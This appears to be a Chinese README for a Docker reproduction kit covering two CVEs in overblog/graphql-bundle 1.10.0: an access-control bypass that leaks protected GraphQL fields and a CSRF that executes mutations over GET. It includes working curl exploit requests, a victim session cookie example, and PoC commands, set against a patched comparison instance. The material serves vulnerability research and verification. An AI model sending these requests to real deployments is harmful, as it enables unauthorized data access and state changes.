# overblog/graphql-bundle 1.10.0 —— 复现镜像 + CVE 复现交付

本目录是交付根目录。包含一个基于真实上游 `overblog/graphql-bundle` 1.10.0 的最小可复现环境
（最小 Symfony 7.4 应用，真实 `AccessResolver` / `GraphController` 源码路径）与两条漏洞复现三件套
（PoC / PCAP / 报告）。镜像内同时用**同一份应用代码**跑一个 1.11.0（含修复 commit）实例作为修复版对照。

- `CVE-2026-158282`（CWE-863 权限绕过，CVSS 3.1 **7.5 HIGH**）：`src/Resolver/AccessResolver.php`
  `processFilter()`（v1.10.0 L81-L112）在非严格模式下把 `hasAccess()` 返回的 **Promise 对象当真值**
  （PHP 对象恒为真）：当字段 `access` 表达式引用 `object`（`TypeBuilder.php` L785-787 → `useStrictAccess=false`）
  且访问检查返回 Promise 时，Promise 解析为 `false` 也不能拒绝访问。攻击者可读取受保护的**标量值**
  （`User.email` / `User.apiToken`）、**列表项**（`User.secrets`）与**连接边**（`User.vaultSecrets`）。
  受影响：overblog/graphql-bundle < 1.11.0；修复 commit
  `89ab67e5ae04b94f7c4312ea94c01ce2f3554d2f`（PR #1256，v1.11.0 解析 thenable 后再判定）。
- `CVE-2026-158283`（CWE-352 CSRF，CVSS 3.1 **6.5 MEDIUM**）：`src/Controller/GraphController.php`
  `createResponse()`（v1.10.0 L57-L69）接受 GET 请求且不区分 GraphQL 操作类型，GET 请求携带的
  `mutation` 会被执行（顶层 GET 导航在受害者会话下改数据）。修复 commit
  `da1e090e0fcf4a7187ba99a7585d6e0e98cf9d43`（PR #1257，v1.11.0 对 GET 非 query 操作返回 405）。
  本条来自种子 CVE-2026-158282 的关键词扩展检索（见 `docs/CVE-2026-158282-nvd-candidates.md`）。
- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、两条 CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-158282.md`、`REPORT-CVE-2026-158283.md`
- PoC：`poc/cve-2026-158282.py`、`poc/cve-2026-158283.py`
- 证据：`evidence/CVE-2026-158282.pcap`、`evidence/CVE-2026-158283.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/CVE-2026-158282-nvd-candidates.md`（NVD/CVE.org 扩展检索：命中 2 / 候选 1 / 已选 1 = CVE-2026-158283，已复现 PASS）
- 镜像 tar：`overblog-graphql-bundle_1.10.0.tar`（校验以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准）

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158282 | PASS | 144 | evidence/CVE-2026-158282.pcap | poc/cve-2026-158282.py | REPORT-CVE-2026-158282.md | overblog/graphql-bundle 1.10.0 (same Symfony app): AccessResolver::processFilter() keeps protected values when promised access resolves false - viewer.email=alice@acme.internal, viewer.apiToken=tok_viewer_9f3c2f158282, list secrets sec-1(sk_live_51H8xQ2eZvKYlo2C158282)/sec-3(AKIAIOSFODNN7EXAMPLE158282), connection edges sec-1/sec-3; fixed 1.11.0 denies the same queries (null + 'Access denied to this field.'); static access:false, strict-mode promise-false and sync object access controls denied on both |
| CVE-2026-158283 | PASS | 156 | evidence/CVE-2026-158283.pcap | poc/cve-2026-158283.py | REPORT-CVE-2026-158283.md | overblog/graphql-bundle 1.10.0 GraphController::createResponse() executes a GraphQL mutation received over GET: GET /?query=mutation{updateDisplayName(name:"csrf-158283-RV-6410e06eb")} (session cookie 'PHPSESSID=victim-session-158283', Referer attacker page) returned HTTP 200 and changed profile.displayName to csrf-158283-RV-6410e06eb (updatedVia=GET); fixed 1.11.0 rejects the same GET mutation with HTTP 405 'Can only perform a mutation operation from a POST request.' and leaves state unchanged while POST mutations and GET queries still work |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum overblog-graphql-bundle_1.10.0.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i overblog-graphql-bundle_1.10.0.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'overblog-graphql-bundle:1.10.0$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

说明：本地构建标签带本机私有命名空间前缀（见 `docker images` 与 tar 内 RepoTags），MANIFEST 的
`image.tag` 只记录 `overblog-graphql-bundle:1.10.0` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 镜像构成（一键启动的复现环境）

- 基础镜像 `php:8.3-cli`（实测 PHP 8.3.38）。构建期用 composer 安装真实上游包：
  `overblog/graphql-bundle 1.10.0` → `/app/vuln`；`overblog/graphql-bundle 1.11.0` → `/app/fixed`
  （同一个最小 Symfony 7 应用，仅 bundle 版本不同；固定 `symfony/framework-bundle 7.4.27`、
  `webonyx/graphql-php 15.54.6` 等，见归档里的 `composer.lock`）。
- `/app/vuln`（1.10.0）与 `/app/fixed`（1.11.0）是同一份应用：
  - `config/packages/overblog_graphql.yaml`：`schema.query=RootQuery`、`schema.mutation=RootMutation`，YAML mapping
  - `config/graphql/types/app.types.yaml`：`RootQuery` / `User` / `Secret` / `secretConnection`(relay-connection) / `Profile` / `RootMutation`
  - `src/Resolver/AppResolver.php`：
    - `viewer`（alice，策略拒绝）、`teammate`（bob，策略允许）两个用户对象
    - `promise($v)` = `PromiseAdapter::createFulfilled($v)`；异步访问策略 `canViewEmail` / `canViewToken` / `canViewSecret`
      返回 `GraphQL\Executor\Promise\Promise`（模拟外部异步策略服务）
    - `profile()` / `updateDisplayName($name)` 读写共享状态 `/tmp/ogb-profile-state.json`，并记录到达 endpoint 的 HTTP 方法
  - 访问控制字段（CVE-2026-158282 用）：
    - `User.email`：`access: '@=query("canViewEmail", object)'`（引用 `object` → 非严格模式；策略 Promise 对 alice 解析 false）
    - `User.apiToken`：`access: '@=query("canViewToken", object)'`（同上）
    - `User.secrets`（`[Secret]`）：`access: '@=query("canViewSecret", object)'`（逐项；独立策略：仅 `isPublic=true` 的 sec-2 应可见）
    - `User.vaultSecrets`（relay connection）：`access: '@=query("canViewSecret", object)'`（逐边；同上）
    - 对照字段：`RootQuery.staticDeniedSecret`（`access: false`）、`RootQuery.strictDeniedSecret`
      （严格模式 Promise=false）、`RootQuery.publicBanner`（严格模式 Promise=true）、`User.legacyPin`
      （同步 `@=object == 999`）、`User.syncSecretLevels`（同步 `@=object == 2`）
  - `RootMutation.updateDisplayName(name)`（CVE-2026-158283 用）：写状态文件的业务 mutation。
- `/app/start.sh`：起两个 PHP 内置服务器（`php -S`）实例：

  | 容器端口 | bundle 版本 | 用途 |
  |---|---|---|
  | 8080 | 1.10.0 | 漏洞版（CVE-2026-158282 权限绕过 + CVE-2026-158283 GET mutation CSRF） |
  | 8081 | 1.11.0 | 修复版对照（同一请求被正确拒绝 / 置 null / 405） |

- GraphQL endpoint：两个实例都是 `/`（`POST` JSON `{"query": "..."}`；也支持 `GET /?query=...`），`/batch` 为批量端点。
- `/app/.../var/cache/prod` 已在构建期 warmup（含生成的定义类）。
- 镜像 `EXPOSE 8080 8081`，`CMD ["/app/start.sh"]`，无认证、无凭据、无数据库。
- 构建材料（`Dockerfile`、`composer.phar`、`app/`、`start.sh`、`build.sh`）不在交付目录，已归档到兄弟目录
  `overblog-graphql-bundle_1.10.0_build/docker/`（可重跑 `bash ../overblog-graphql-bundle_1.10.0_build/docker/build.sh` 重新构建）。

## 启动与访问

镜像不需要额外配置或环境变量，默认监听 `0.0.0.0:8080`（1.10.0）与 `0.0.0.0:8081`（1.11.0）：

```bash
docker run -d --name ogb-repro-158282 \
  -p 127.0.0.1:19380:8080 -p 127.0.0.1:19381:8081 "$IMG"

# 正常可达（GraphQL 根类型）
curl --noproxy '*' -sS -H 'Content-Type: application/json' \
  -d '{"query":"{ __typename }"}' http://127.0.0.1:19380/        # {"data":{"__typename":"RootQuery"}}

# CVE-2026-158282：1.10.0 泄露受保护标量，1.11.0 拒绝
curl --noproxy '*' -sS -H 'Content-Type: application/json' \
  -d '{"query":"{ viewer { email apiToken } }"}' http://127.0.0.1:19380/
#   -> {"data":{"viewer":{"email":"alice@acme.internal","apiToken":"tok_viewer_9f3c2f158282"}}}
curl --noproxy '*' -sS -H 'Content-Type: application/json' \
  -d '{"query":"{ viewer { email apiToken } }"}' http://127.0.0.1:19381/
#   -> email/apiToken 均为 null + extensions.warnings "Access denied to this field."

# CVE-2026-158282：列表项与连接边（1.10.0 全泄露，1.11.0 仅公开项 sec-2）
curl --noproxy '*' -sS -H 'Content-Type: application/json' \
  -d '{"query":"{ viewer { secrets { id isPublic } } }"}' http://127.0.0.1:19380/
curl --noproxy '*' -sS -H 'Content-Type: application/json' \
  -d '{"query":"{ viewer { vaultSecrets(first: 3) { totalCount edges { node { id isPublic } } } } }"}' http://127.0.0.1:19380/

# CVE-2026-158283：GET 携带 mutation 在 1.10.0 执行（200），1.11.0 拒绝（405）
curl --noproxy '*' -sS -G -H 'Cookie: PHPSESSID=victim-session-158283' \
  --data-urlencode 'query=mutation { updateDisplayName(name: "csrf-pwned") }' \
  http://127.0.0.1:19380/ -w '\nHTTP %{http_code}\n'
curl --noproxy '*' -sS -G -H 'Cookie: PHPSESSID=victim-session-158283' \
  --data-urlencode 'query=mutation { updateDisplayName(name: "csrf-pwned") }' \
  http://127.0.0.1:19381/ -w '\nHTTP %{http_code}\n'
curl --noproxy '*' -sS -H 'Content-Type: application/json' -d '{"query":"{ profile { displayName updatedVia } }"}' http://127.0.0.1:19380/
```

PoC 与一键验证（详见各报告 §4）：

```bash
python3 poc/cve-2026-158282.py --target http://127.0.0.1:19380   # 末行 REPRO_VERDICT: PASS ...
python3 poc/cve-2026-158283.py --target http://127.0.0.1:19380   # 末行 REPRO_VERDICT: PASS ...
bash <kit>/scripts/repro-verify.sh poc/cve-2026-158282.py --target http://127.0.0.1:19380 \
  --cve CVE-2026-158282 --project . --capture-filter "tcp port 19380 or tcp port 19381" --iface lo --update-manifest
```

## 已知现象（不是镜像坏了）

- 无 query 的 `GET /` 返回 **HTTP 400**（`An Error Occurred: Bad Request`），这是 bundle/Parser 对缺 `query` 的正常响应；
  GraphQL 请求请用 `POST /` + JSON 或 `GET /?query=...`。
- 两个实例共用容器内 `/tmp/ogb-profile-state.json`（CVE-2026-158283 的状态）；PoC 每次都会先 POST 重置基线，可重复运行。
- 用 PHP 内置服务器（单进程）；并发请求会串行处理，串行调用 PoC 不受影响。
- `secrets` / `vaultSecrets` 在 1.11.0 下被拒绝的项是 `null`（列表项与连接边节点），不再产生 `extensions.warnings`
  （标量字段被拒绝才会产生 `extensions.warnings`）——这是 1.11.0 修复实现的既有行为（keyed list 位置保留）。
- PoC 默认在开始等 0.6s、结束等 0.8s：这是给宿主机 `dumpcap` 抓包留出挂载/排空时间（配合 `repro-verify.sh --capture-filter`），
  与漏洞无关；可用环境变量 `POC_START_SETTLE` / `POC_END_SETTLE` 调整。

## 安全声明

- 镜像内**无任何认证/口令**，是刻意设计的最小复现环境；`docker run -P` 默认会发布到宿主所有接口，
  **严禁暴露到公网或不可信网络**。请像 README 示例那样只绑定 `127.0.0.1`。
- 镜像里的「秘密」值（`sk_live_...`、`AKIA...`、`tok_...`）都是**虚构的演示字符串**，不是真实凭据。

## 这个环境不展示什么（边界）

- 它不模拟真实应用的认证/会话体系：CVE-2026-158282 的触发不需要认证；CVE-2026-158283 的 CSRF 里
  「浏览器自动附带会话 Cookie」由 PoC 显式 `Cookie`/`Referer` 头模拟（应用本身不校验会话）。
- 它只用 bundle 默认 `SyncPromiseAdapter`，未展示 React promise adapter（`overblog_graphql.react.promise_adapter`）路径。
- 它只用 PHP 内置服务器（未用 nginx/php-fpm）。
- 它是单镜像 `role=repro`；修复版对照（1.11.0）在同一镜像的 8081 端口，不是单独交付的修复镜像。
- 扩展复现仅按配置做了一轮（种子 CVE-2026-158282 → 候选 CVE-2026-158283），未递归扩展；检索通道 `api+cveorg`
  （NVD 网页检索不可用时降级到 NVD API，并用 CVE.org 补全种子 CPE），详见 `docs/CVE-2026-158282-nvd-candidates.md`。
